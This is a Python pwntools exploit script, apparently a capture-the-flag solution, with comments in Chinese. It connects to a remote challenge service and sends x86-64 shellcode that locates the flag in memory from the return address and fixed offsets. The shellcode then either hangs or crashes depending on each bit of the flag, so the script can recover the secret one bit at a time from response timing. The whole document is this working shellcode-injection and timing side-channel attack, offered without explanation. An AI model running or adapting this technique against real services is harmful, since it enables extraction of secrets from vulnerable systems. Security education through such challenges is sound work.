from pwn import *
import time

context.arch = 'amd64'
# r = process('/home/chal/chal')
r = remote("chals1", 50300)

# 透過 objdump、nm、GDB 驗證
RET_OFFSET = 0x144d
FLAG_OFFSET = 0x4040

SC_SIZE = 0x100
ROUNDS = 1000
THRESHOLD = 0.1

def test_bit(byte_index, bit_index, last_round=False):
    mask = 1 << bit_index

    sc = asm(f'''
        mov rax, [rsp]
        sub rax, {RET_OFFSET}
        add rax, {FLAG_OFFSET}

        mov bl, byte ptr [rax + {byte_index}]
        test bl, {mask}
        jnz slow

    fast:
        ud2

    slow:
        jmp slow
    ''')

    assert len(sc) <= SC_SIZE
    sc = sc.ljust(SC_SIZE, b'\x90')

    start = time.perf_counter()
    r.send(sc)

    if last_round:
        r.recvuntil(b'bye\n')
    else:
        r.recvuntil(b'shellcode> ')

    cost = time.perf_counter() - start
    return int(cost > THRESHOLD)


r.recvuntil(b'shellcode> ')

flag = bytearray()
used_rounds = 0

# 每個 byte 測 8 bits
for byte_index in range(min(0x80, ROUNDS // 8)):
    val = 0

    for bit_index in range(8):
        used_rounds += 1

        bit = test_bit(
            byte_index,
            bit_index,
            last_round=(used_rounds == ROUNDS)
        )
        val |= bit << bit_index

    if val == 0:
        break

    flag.append(val)

    print(f'flag[{byte_index:02d}] = 0x{val:02x} '
          f'({chr(val) if 32 <= val <= 126 else "."})')

    if val == ord('}'):
        break

print('\n========== RESULT ==========')
print('Flag:', flag.decode(errors='replace'))
print('Rounds used:', used_rounds)

r.close()
